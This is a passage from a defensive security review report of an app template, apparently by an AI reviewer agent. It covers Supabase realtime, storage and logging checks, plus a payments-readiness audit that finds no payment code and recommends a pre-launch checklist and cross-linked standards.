`apps/web/lib/logging/index.ts` is the canonical server-side logger. Pattern:

- `callRpc(fnName, params)` wraps every log call in try/catch (line 18)
- On RPC failure, falls back to `reportError` (which has its own scrubbing)
- In non-prod, also `console.error`s the failure (line 26)
- All 5 helpers (`logError`, `logWarn`, `logInfo`, `logDebug`, `logAudit`, `logAnalytics`, `logIntegration`) flow through `callRpc`

**Positive observations:**

- Two-tier defense: DB write is canonical (durability), observability is opt-in fallback (alerting). Even if PostHog is down or unwired, the audit trail lands in `system_logs`/`audit_logs`/`integration_logs`.
- Logging never throws (best-effort by design). Confirmed by the try/catch wrapper at line 18.
- Uses `service_role` client (line 19) which is correct for server-side log writes (bypasses the table RLS that requires admin-only SELECT).

### Checklist results (Domain 8 scope)

| Check | Status |
|---|---|
| Realtime channels using `private: false` for user/admin data | PASS (0 callsites of `private: false`; all 5 broadcast topics use `private=true`) |
| Storage buckets with `public: true` for private user data | PASS (only `avatars` is public, intentional + documented in ADR-0087 / iter-7 baseline) |
| `realtime.messages` SELECT policies lost in squash | FAIL (Domain 2 P0 #2; NOT re-flagged here per scope; topic inventory provided above for fix) |
| Realtime cleanup on component unmount | PASS (5/6 subscribers); 1 of 6 (`legal-realtime-watcher`) has minimal cleanup -- not a leak today since channel is dead anyway |
| TOKEN_REFRESHED handling | PASS (5/6); 1 of 6 missing in same component as P1 |
| SIGNED_OUT handling | PASS (5/6); 1 of 6 missing in same component as P1 |
| Storage upload path includes user ID | PASS (all 3 user-data buckets enforce `(storage.foldername(name))[1] = auth.uid()` at INSERT) |
| Storage download URL goes through auth check | MIXED (avatars public by design; files+temp via signed URLs + RLS) |
| Storage MIME magic-byte validation | PASS for images (client-side `validate-image.ts`); MIXED for non-images (client+EF declared MIME, no server-side byte check on `files` bucket -- acceptable for template default given user-owned-folder RLS bound) |
| Observability logging PII | PASS via `scrubContext`; latent leak via console.error -- see P2 finding |
| Server logs with raw errors / SQL details | PASS (logger.ts uses RPC + `reportError` fallback; raw errors stay server-side) |
| Storage bucket public flag misuse | PASS (intentional + documented) |
| Realtime channel names predictable | PASS (admin topics are admin-policy-gated; user topic embeds JWT-validated `auth.uid()::text`) |
| Content-Disposition on storage downloads | NOT VERIFIED (Supabase Storage default behavior; out of template control unless an EF wraps download -- no such EF exists, so default applies) |
| Storage files virus-scanned | N/A (acceptable for template; documented as fork-time concern below) |
| console.log in realtime event handlers | PASS (only `useRealtimeChannel:83-88` has a dev-gated warning) |
| Realtime exponential backoff on errors | RELIED on supabase-js default behavior; no custom retry logic in the hooks |
| Observability disabled in dev | PASS via `isObservabilityEnabled()`; documented in `environment.ts` |
| `console.error` PII risk in hooks | FAIL (8 of 9 hooks pass raw error objects -- P2 above) |

### Positive observations

- **The `useRealtimeChannel` factory is exemplary.** It collapses 4 near-clone hooks (admin users, audit logs, app settings, legal pages) into one. The dev-only 30s silence warning is a textbook example of "make silent failures loud during development". Iter-8 hardening (the warning) is preserved post-squash because it lives in client code.
- **`useRealtimeNotifications` ref-counted registry** (line 86) is a quality detail. Two consumers (notification panel + bell badge) on the same QueryClient share one channel; subsequent unmounts decrement the count and only the last unmount tears down. Prevents the silent-double-subscribe race that plagued the iter-6 baseline.
- **Storage upload flow is well-designed**: Phase 1 EF validates + creates DB row + mints signed URL; Phase 2 direct browser-to-Storage. Orphan-row + orphan-storage are both recoverable via janitor (orphan-row=is_confirmed=false queryable; orphan-storage logged as critical for cron retry). The order-of-ops rationale is comment-documented at the call sites.
- **Magic-byte validation for images** in `_internal/validate-image.ts` correctly handles WebP's RIFF container quirk (bytes 0-3 = "RIFF", bytes 8-11 = "WEBP"). Reads only the first 12 bytes; doesn't crash on tiny files.
- **`packages/storage/src/avatar.native.ts` security details:** explicit comment to NOT log `session.access_token` in retry/error paths (line 105-107); sanitizes raw Storage REST errors via `toUploadUserMessage` so "new row violates row-level security policy" never reaches the UI (line 122-125).
- **`scrub.ts` is exactly the right size**: 50 lines, three regex (JWT first to avoid email regex eating JWT prefix), MAX_DEPTH=4 to prevent stack overflow on cyclic-ish inputs.
- **`isObservabilityEnabled()`** correctly defaults OFF in localhost AND requires explicit opt-in (`NEXT_PUBLIC_OBSERVABILITY_ENABLED=true`) instead of "on by default in dev". Prevents accidental dev-noise events polluting the production PostHog project.
- **`flushAt: 1, flushInterval: 0` on posthog-node** (line 15) means no buffered events on a serverless cold-restart. Each event flushes immediately. For a forkable template this is correct (low traffic, predictable cost; trade-off is network chattiness which is fine).
- **`reportError` swallows reporter throws** (`observability/index.ts:30-33` -- catch on the dynamic import). Iter-8 follow-up fixed this in `packages/db/src/errors.ts:27-31` too. Two layers ensure observability bugs never become meta-errors.
- **Logging layer (lib/logging/index.ts) chooses service_role + try/catch + reportError fallback** correctly. Even if a fork breaks `log_event` (e.g., schema-cache miss or RPC rename), the error surfaces in PostHog instead of crashing the auth path.
- **Storage policies all use the per-row scoped pattern** `(storage.foldername(name))[1] = auth.uid()` with `TO authenticated` (except the iter-8 squash regression on avatars, tracked separately).
- **`temp` bucket** is the staging area for the 2-phase signed-URL flow. Separate from `files` bucket. Means a fork can run a cron to TRUNCATE/cleanup `temp` independently without touching confirmed files. Good operational separation.

### Verdict

**Approve with Suggestions.** Domain 8 posture is strong overall: 0 P0, 1 P1, 2 P2, 2 P3, 1 Nit. The P1 (`legal-realtime-watcher` missing `private: true` + ambiguous mount scope) needs a deliberate fix pairing with Domain 2's P0 #2 because both touch the same trust boundary. The two P2s are template-fork-time hardening that propagate to every fork. The P3s are observability + URL composition refinements.

Recommended fix ordering:

1. **First** (paired with Domain 2 P0 #2): resolve the `legal-realtime-watcher` ambiguity. Decision needed: is the public-mounted watcher intentional? If yes, the trigger needs `private=false` + a non-private topic. If no, delete the mount in `(marketing)/legal/layout.tsx` and keep only the admin-tab mount. Then re-emit the `realtime.messages` SELECT policies per the topic inventory table above.
2. **Then** (mechanical, 10 min): replace the 8 `console.error(err)` callsites in shared hooks with `reportError(err)` or shape-only logging. Closes the future-session-replay leak class.
3. **Then** (documentation, 15 min): add the "When avatars become non-shareable" paragraph to `storage-and-images.md` + the URL-leaks-UUID note. Prevents forks from inheriting the public-bucket choice blindly.
4. **Optional** (P3 hardening): extend the dev-only silence warning to preview environments via `VERCEL_ENV` check.

No findings re-flag closed iter-7/8 items. No new rules or standards are needed; the P1 is a cross-domain coordination issue with Domain 2's P0 #2, and the P2/P3s are gap-documentation issues against existing standards.

---

## Iter-9 results: Domain 7 Payments, Fintech, and Integrations (2026-05-22)

Scope: full sweep for ANY Stripe, RevenueCat, Paddle, LemonSqueezy, or payment-related runtime code, schema, env vars, or scaffolding. Reviewer: security-reviewer (opus). Baseline: post-iter-8 squash on `dev` (clean tree).

**Implementation status: NOT IMPLEMENTED.** The Pareto template currently ships ZERO payment runtime code. Payments are documented as a planned roadmap feature (`README.md:266`, `docs/product/roadmap-ideas.md`, `docs/product/roadmap.md`) and a prior `stripe_webhook_events` idempotency-ledger scaffold + `_examples/stripe-webhook/` Edge Function were explicitly REMOVED on 2026-05-18 per **ADR-0094** (`docs/decisions/0094-remove-integration-stripe-ai-usage-logs.md`). The removal rationale is correct: scaffolding for a feature not yet shipped is dead weight per the template philosophy ("each artifact must serve a fork from day one, or not be").

Final tally: **P0=0, P1=0, P2=1 new, P3=2 new, Nit=1 new.** No P0/P1. No payment-anti-pattern is baked into the template. The findings are documentation-gap and fork-readiness issues: the template doesn't yet warn forks about what they need to implement BEFORE going live with payments, and the README still lists "Payments (planned)" without a pre-launch checklist link.

### Implementation inventory (what IS vs what ISN'T)

**What IS present:**

- `integration_logs` table + `log_integration_event()` RPC + `logIntegration()` wrapper in `apps/web/lib/logging/index.ts:101`. Comment on line 100 mentions "Stripe" as an example consumer, but the only active caller is the Resend email send path in `apps/web/lib/email/index.ts`. This is the foundation a Stripe webhook would use to log outbound/inbound API events. Schema: `service`, `direction`, `status_code`, `request_summary`, `duration_ms`, `error_text`. Admin-only SELECT, append-only via SECURITY DEFINER RPC, role-gate hardened in iter-8.
- `agent-os/standards/integrations/stripe-integration.md` (~180 lines): canonical Stripe patterns (Checkout Sessions over Payment Intents, embedded UI mode, `automatic_tax`, Customer Portal, restricted keys `rk_*`, `constructEventAsync` for Deno EFs, Connect with `controller` properties, metadata for DB linking).
- `agent-os/standards/integrations/fintech-best-practices.md` (~250 lines): money in cents/DECIMAL (never FLOAT), idempotency keys on every financial mutation, append-only audit trails with `parent_id` + `type` + `idempotency_key`, DB-backed config for platform fees and trial days.
- `agent-os/standards/integrations/revenuecat-patterns.md`: RevenueCat best practices (server-side verification via webhook).
- `agent-os/standards/supabase/payment-security.md`: payment-specific security rules.
- `agent-os/standards/supabase/webhook-handling.md`: generic webhook handler pattern.
- `agent-os/standards/supabase/serverless-webhook-reliability.md`: idempotency, replay protection, retry handling.
- Doc scaffolds in `docs/infrastructure/stripe/README.md` and `docs/archive/features-backlog/stripe/` (subdirs: checkout, connect, invoices, pricing, subscriptions, webhooks): all marked `STATUS: not-implemented`. Frontmatter is correct; content is empty placeholders.
- `stripe-cli` and `cloudflared` installed at machine level for webhook dev (per `docs/operations-sop/machine-setup.md`). `/local-tunnel` skill covers Stripe + RevenueCat among 9 services. No project-level config or env vars.
- README, fork-guide, roadmap all mention Stripe/payments as a planned feature.

**What IS NOT present (verified by grep across `apps/`, `packages/`, `supabase/`, root configs):**

- No `apps/web/lib/stripe/` directory.
- No `packages/stripe/` directory.
- No `apps/web/app/api/stripe/` route handler.
- No `apps/web/app/(app)/portal/billing/` UI surface. Portal contains only `dashboard/`, `account/`, `_examples/` (Server Action form demo).
- No `supabase/functions/stripe-webhook/` Edge Function (removed per ADR-0094).
- No `apps/mobile/src/lib/revenuecat/` integration.
- No `stripe`, `@stripe/stripe-js`, `@stripe/react-stripe-js`, `react-native-purchases`, `@revenuecat/react-native-purchases`, `@paddle/`, `@lemonsqueezy/` package in ANY `package.json` (root, apps/web, apps/mobile, all 9 packages/*).
- No DB table named `customers`, `products`, `prices`, `subscriptions`, `invoices`, `payments`, `orders`, `transactions`, `charges`, or `entitlements` in the squashed baseline migration.
- No `STRIPE_SECRET_KEY`, `STRIPE_PUBLISHABLE_KEY`, `STRIPE_WEBHOOK_SECRET`, `STRIPE_*` env var in `apps/web/.env.example`, `apps/mobile/.env.example`, `supabase/config.toml`, `apps/web/lib/env.ts`, or `apps/mobile/src/lib/env.ts`.
- No `REVENUECAT_*` env var anywhere.
- No `FLOAT` / `REAL` / `DOUBLE PRECISION` column anywhere (live grep against the 4897-line squashed baseline returns zero column-type matches: the only `FLOAT`/`REAL` matches are in `realtime.send()` function-call lines, unrelated to schema types).
- No `whsec_` literal, no `sk_live_` literal in tracked source (only `sk_live_*` style appears as: (a) `.env.example` documentation placeholder for `SHADCNBLOCKS_API_KEY` (commented out; shadcnblocks uses Stripe-like prefix for their own pricing system but it is NOT a Stripe secret); (b) a test fixture in `errors-zod-sanitization.test.ts` that DELIBERATELY constructs `sk_live_AAABBBCCC` to assert the error sanitizer redacts it. Both pre-confirmed clean in iter-9 Domain 5).
- No idempotency-key infrastructure in any RPC (would be needed before first financial mutation).
- No webhook signature verification utility (would need to be created with `stripe.webhooks.constructEventAsync` for Deno EFs per the standard).

### Findings

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| payments:template-readme:no-pre-launch-checklist | P2 should-fix | Template fork-readiness / Payments documentation | `README.md:266` + absence of any `BEFORE GOING LIVE WITH PAYMENTS` checklist anywhere | The README declares "Payments (planned): Stripe integration (checkout, subscriptions, webhooks with signature verification)" but does NOT include or link to a pre-launch checklist that a fork must complete before processing real money. The standards `agent-os/standards/integrations/stripe-integration.md` and `fintech-best-practices.md` document the patterns, but they are reference material, not a fork-time gate. Three concrete risks for any fork that adopts Stripe without finding the standards first: (1) money stored as FLOAT instead of INTEGER cents/DECIMAL (silent rounding corruption: $0.30 stored as 0.30000000000000004 in retained earnings ledger); (2) webhook signature verification omitted or done with sync `constructEvent` (which fails silently in Deno Edge Functions and may be skipped under deadline pressure); (3) idempotency keys missing on `paymentIntents.create` retries (double-charges on Stripe API timeout retries; users see "Insufficient funds" on second attempt and call support). For a forkable template these are NOT theoretical: every fork inherits the gap until the first incident. Fix: add a "Payments: before going live" section to `README.md` and `docs/fork-guide.md` linking to a new `docs/operations-sop/payments-pre-launch-checklist.md` that enumerates (a) money column types, (b) webhook signature verification with `constructEventAsync`, (c) idempotency keys on every Stripe call, (d) audit trail append-only design, (e) test mode vs live mode key separation, (f) `payment=(self)` Permissions-Policy directive (already flagged as missing in iter-9 Domain 4 P2 `frontend:next-config:permissions-policy-incomplete`), (g) PCI scope reduction via Stripe Checkout (never handle card numbers directly). The standards already contain the content; the gap is discoverability AT THE MOMENT a fork is enabling payments. | Open | -- |
| payments:standards-cross-link:fintech-not-required-reading | P3 hardening | Standards cross-reference | `agent-os/standards/integrations/stripe-integration.md` + `agent-os/standards/integrations/fintech-best-practices.md` + `agent-os/standards/index.yml` (cross-link gap) | The two standards exist but are not cross-linked in a way that surfaces them at edit time when a fork begins writing payment code. `stripe-integration.md` references `webhook-handling` and `payment-security` but does NOT link to `fintech-best-practices.md` (which contains the FLOAT-vs-INTEGER and idempotency-key rules). A fork developer reading the Stripe standard first will miss the foundational money-storage rule. Risk: the very first Stripe migration creates `amount FLOAT` and the rest of the codebase compounds the precision loss. Fix: add a top-of-file MANDATORY callout in `stripe-integration.md` stating "Before implementing ANY payment code, read `fintech-best-practices.md` (money column types, idempotency, audit trails)" and ensure both standards are auto-injected when builder agents touch files under `apps/web/lib/stripe/`, `supabase/functions/*-webhook/`, or migrations matching `*payment*`/`*subscription*`/`*billing*`/`*invoice*`. | Open | -- |
| payments:no-payment-table-naming-rule | P3 hardening | Rule gap (template fork-prevention) | (no file: rule does not exist) | No `~/.claude/rules/` or project `.claude/rules/` rule fires when a fork creates a migration that ADDs a money-storing column (`amount`, `price`, `total`, `subtotal`, `tax`, `fee`, `refund_amount`, `balance`, `credit`, etc.) without using `INTEGER` (cents) or `DECIMAL(N, 2)`. The `fintech-best-practices.md` standard documents the rule but enforcement depends on a builder/reviewer reading the standard. For a forkable template, an edit-time grep-based rule is cheap and prevents the highest-cost class of fintech bugs (silent rounding). Same rule should flag any column named `amount`, `price`, `total`, `subtotal`, `tax`, `fee` with type `float`, `real`, `double precision`, or `numeric` without explicit precision/scale. Fix: add `~/.claude/rules/fintech-money-column-types.md` (or project-level `.claude/rules/fintech-column-types.md`) with paths-glob `supabase/migrations/**/*.sql` and a trigger that scans for the pattern `(amount|price|total|subtotal|tax|fee|refund_amount|balance|credit|charge|payment)\s+(float|real|double\s+precision|numeric)\b` and surfaces `[fintech: critical]` flag with a citation to the standard. NOTE: this is a PROACTIVE rule for the template's evolution; the template itself has zero money columns today so there is nothing to fix at the SQL level. | Open | -- |
| payments:logging-comment-stale-reference | Nit | Documentation drift | `apps/web/lib/logging/index.ts:100` | The JSDoc comment on `logIntegration()` reads "Record an inbound/outbound third-party API call (Resend, OpenRouter, Stripe, etc.)". After ADR-0094 (2026-05-18) removed the Stripe webhook scaffold and OpenRouter is not yet logged via this path (`/api/ai/chat/route.ts` calls `logError` directly, not `logIntegration`), the only ACTIVE consumer is Resend in `apps/web/lib/email/index.ts`. The comment promises three example consumers; only one is real. A fork developer reading the comment will assume the AI chat path uses this logger and may skip implementing logging when they integrate Stripe. Fix: update the comment to "Record an inbound/outbound third-party API call (Resend today; Stripe / RevenueCat / external APIs when added)" so the active vs aspirational distinction is explicit. Cross-ref ADR-0094. | Open | -- |

### Template fork-readiness assessment

**Would a fork following the README be safe to go live with payments?** No, not without additional homework. The README accurately labels payments as "planned" (not yet shipped), but does not link to the standards that contain the safety rules. A fork developer who:

1. Reads `README.md`, sees "Payments (planned)", and implements Stripe themselves;
2. Searches `agent-os/standards/integrations/` and finds `stripe-integration.md`;
3. Implements Checkout Sessions correctly (the standard is excellent on this);

...would still be at risk of:

- Creating `amount FLOAT` in the first payment migration (missed `fintech-best-practices.md`).
- Skipping the idempotency key on `paymentIntents.create` (covered in `fintech-best-practices.md`, not in `stripe-integration.md`).
- Using sync `stripe.webhooks.constructEvent` in a Deno Edge Function (covered in `stripe-integration.md`, but a copy-paste from Node examples on the web is the more likely source).
- Mutating financial records with `UPDATE` instead of appending corrections (covered in `fintech-best-practices.md`).
- Storing webhook secret in `NEXT_PUBLIC_*` (covered in `~/.claude/rules/security-first.md` but only if the rule auto-loads at edit time).

The gap is NOT in the standards content. The standards are complete. The gap is in the path from "fork the template" to "find the right standard at the right moment". Two interventions close it: the P2 pre-launch checklist (discoverable from README) and the P3 cross-linking + auto-injection rule.

**Payments scaffolding anti-patterns baked in: NONE.** The template ships clean. ADR-0094 explicitly removed the prior `stripe_webhook_events` scaffold because it was not yet wired; the decision was correct per template philosophy. There is no half-implementation that a fork must un-do.

**Webhook scaffolding security review: N/A.** No webhook code exists in the template (`/api/auth/logout` is a same-origin POST, not a webhook; `apps/web/app/api/ai/chat/route.ts` is AI streaming, not a webhook). When forks add Stripe / RevenueCat / Resend-inbound webhooks, they MUST go to `supabase/functions/` per `~/.claude/agent-os/standards/global/backend-layer-selection.md` (NEVER `apps/web/app/api/` because Vercel rollbacks would lose webhook idempotency state).

### Checklist results (Payments scope)

| Check | Status |
|---|---|
| Stripe webhook signature verification (P0) | N/A (no webhook code exists) |
| Money stored as FLOAT / REAL / DOUBLE PRECISION (P0) | PASS (no money columns exist; grep across baseline migration returns zero column-type matches) |
| Financial records mutated via UPDATE (P0) | N/A (no financial tables exist) |
| Stripe API calls missing idempotency keys (P0) | N/A (no Stripe API calls exist) |
| Stripe secret key in `NEXT_PUBLIC_*` / `EXPO_PUBLIC_*` (P0) | PASS (no Stripe env vars exist; verified by grep across `apps/web/.env.example`, `apps/mobile/.env.example`, `lib/env.ts`, mobile `env.ts`, `supabase/config.toml`) |
| RevenueCat client-side entitlement gating data access (P0) | N/A (no RevenueCat integration) |
| Webhook handler not idempotent across replays (P1) | N/A (no webhook handlers) |
| Missing replay attack protection (5-min timestamp window) (P1) | N/A (no webhook handlers) |
| Missing rate limiting on payment endpoints (P1) | N/A (no payment endpoints) |
| Financial audit trail missing (who/when/with-what-data) (P1) | N/A (no financial mutations; for non-financial mutations, `audit_logs` + `log_audit_event` + `set_audit_user` trigger pattern is in place per iter-7/8) |
| Subscription status stored without periodic re-validation (P2) | N/A (no subscription state) |
| Stripe idempotency key not rotated on retry (P2) | N/A |
| Payment amount validated client-side only (P2) | N/A (no payment validation surface exists) |
| Template "BEFORE GOING LIVE" checklist present | **FAIL** (see P2 finding above) |
| Payment env vars in `.env.example` with FILL_IN markers | N/A (no payment env vars yet documented) |
| README warns about what payment scaffolding is NOT implemented | PARTIAL (README labels as "planned" but does not link to the pre-launch standards) |
| `payment=(self)` directive in Permissions-Policy | **FAIL** (already flagged as `frontend:next-config:permissions-policy-incomplete` P2 in iter-9 Domain 4 — bundle the fix) |
| Standard `fintech-best-practices.md` present | PASS |
| Standard `stripe-integration.md` present | PASS |
| Standard `supabase/payment-security.md` present | PASS |
| Standard `supabase/webhook-handling.md` present | PASS |
| Standard `supabase/serverless-webhook-reliability.md` present | PASS |
| Standard `integrations/revenuecat-patterns.md` present | PASS |
| `/local-tunnel` skill covers Stripe webhook dev | PASS (stripe-cli native + 9 services documented) |
| `stripe-cli` installed at machine level | PASS (documented in machine-setup.md) |
| ADR documenting removal of prior Stripe scaffold | PASS (ADR-0094, 2026-05-18) |

### Re-audit of iter-7/8 baseline (Payments scope only)

No prior Payments findings to re-audit. The iter-8 Backend audit (Domain 3, 2026-05-22) confirmed "No webhooks present" and "Webhook signature verification: N/A (no webhooks present)". Re-confirmed clean today; the ADR-0094 removal is intact (no `stripe_webhook_events` table in the squashed baseline, no `check_and_record_webhook_event()` RPC, no `_examples/stripe-webhook/` directory).

### Positive observations (Payments)

- **ADR-0094 is exemplary template hygiene.** Removing the prior `stripe_webhook_events` scaffold + `check_and_record_webhook_event()` RPC + example Edge Function on 2026-05-18 was the right call. A scaffold not wired to a real handler is dead weight, AND it baked in a business-model assumption (the table schema) that may not match the fork's eventual needs. The ADR documents the decision crisply and retains the spec in author project memory for future re-instation.
- **Standards quality is high.** `fintech-best-practices.md` ships with concrete BAD-vs-GOOD examples for FLOAT-vs-INTEGER, idempotency keys, append-only audit trails, and DB-backed config. `stripe-integration.md` correctly prescribes Checkout Sessions (not Payment Intents), `constructEventAsync` for Deno EFs, restricted keys (`rk_*`) over full secret keys, Connect with `controller` properties (current Stripe API pattern), and `automatic_tax`. Both are forkable as-is.
- **`integration_logs` foundation is in place.** When Stripe lands, the infrastructure for logging every inbound webhook + outbound API call (with `service`, `direction`, `status_code`, `duration_ms`, `error_text`) is ready. Admin-only SELECT, SECURITY DEFINER append-only writes, role-gate hardened in iter-8 (`5f3fc42`). Forks don't need to build this from scratch.
- **Backend layer rule blocks the wrong placement.** `~/.claude/agent-os/standards/global/backend-layer-selection.md` + project `.claude/rules/backend-layer-selection.md` would surface an edit-time warning if a fork tried to place `app/api/stripe-webhook/route.ts` in `apps/web/` (Vercel rollback risk on idempotency state). This is the most expensive Stripe anti-pattern (Vercel rollback drops webhook idempotency state; charges replay), and the rule already exists.
- **`/local-tunnel` covers Stripe webhook development.** The skill at `~/.claude/skills/local-tunnel/` handles stripe-cli native flow (which preserves signature verification, unlike a tunnel that strips headers). `stripe-cli` and `cloudflared` are pre-installed per `docs/operations-sop/machine-setup.md`. Fork developers can test webhooks locally without infrastructure churn.
- **No FLOAT/REAL anywhere in the schema today.** Even though there are no money columns yet, the team's data modeling defaults (INTEGER, UUID, TIMESTAMPTZ, NUMERIC for non-money decimals) are aligned with fintech-best-practices.md. The first Stripe migration will not have to overcome a "we usually use FLOAT" precedent.
- **No `whsec_` / real `sk_live_` / `pk_live_` literal in tracked source.** Verified by repo-wide grep. The only matches are test fixtures and `SHADCNBLOCKS_API_KEY` (which uses Stripe-prefix convention for their own pricing system; the value in `.env.local` is gitignored and is NOT a Stripe key).
- **Two-adapters policy (ADR-0080)** applies if Stripe is added: the Node `apps/web/lib/email/` and Deno `supabase/functions/_shared/email.ts` pattern is the template. A Stripe webhook handler will live in `supabase/functions/stripe-webhook/` (Deno) per the backend-layer rule, and any `apps/web/lib/stripe/` adapter for server-side checkout-session creation will need to port semantics together. The policy is documented and reviewable.

### Standards improvement opportunity

[standard-radar: nice-to-have] `agent-os/standards/integrations/stripe-integration.md` does not currently link to `fintech-best-practices.md` from its top-of-file. The "Related Standards" section in `docs/infrastructure/stripe/README.md` links three standards (`stripe-integration.md`, `payment-security.md`, `webhook-handling.md`) but NOT `fintech-best-practices.md`. The same gap exists in `docs/archive/features-backlog/stripe/README.md`. Two suggested edits (wait for human authorization before applying):

1. Add to top of `agent-os/standards/integrations/stripe-integration.md`:
   ```
   > MANDATORY before implementing ANY payment code: read `fintech-best-practices.md` (money column types, idempotency, audit trails). The patterns below assume that foundation.
   ```
2. Add `fintech-best-practices.md` to the "Related Standards" lists in both `docs/infrastructure/stripe/README.md` and `docs/archive/features-backlog/stripe/README.md`.

### Verdict

**Approve.** Payments posture is at the only correct state for a "not yet implemented" feature: nothing wired, nothing leaking, no anti-pattern baked in, standards complete, ADR-0094 cleanly documents the prior scaffold removal. The one P2 (pre-launch checklist) is a fork-time discoverability gap that pays back the first time a fork enables payments. The two P3s (standards cross-link, fintech-money-column rule) are template polish. The Nit (logging comment) is a doc drift cleanup that piggybacks on the next logging touch.

No release blocker. No regressions. No re-flags of iter-7/8/9-prior items. The template is correctly positioned for forks to ADD payments safely, provided the P2 discoverability fix lands before the next squash to main so fork developers find the safety net at the moment they search the README for "Stripe".

### Post-run improvement radar

[skill-radar: nice-to-have] `~/.claude/skills/security-review/SKILL.md` `references/fintech-rules.md` covers "money stored as FLOAT" and "idempotency keys" but the checklist does not currently surface "template-readiness" as a distinct dimension when payments are NOT YET implemented. This review's most-leverage finding (P2 pre-launch checklist) is a class the SKILL did not specifically prompt for: it was derived from the task prompt's "Template-specific checks" section, not from the SKILL itself. Where to add: in `references/fintech-rules.md`, add a section "When the project does NOT implement payments yet" listing: (a) is there a "before going live with payments" checklist in README/fork-guide? (b) are fintech standards cross-linked from the Stripe-integration standard? (c) is `payment=(self)` already in Permissions-Policy so the directive doesn't become a missing-default during the payments-enable PR? Source signal: this run's P2 + two P3s all came from template-readiness gaps, not from runtime exploit paths. Apply via `/skill-creator` (edit mode) on the references file after human authorization.
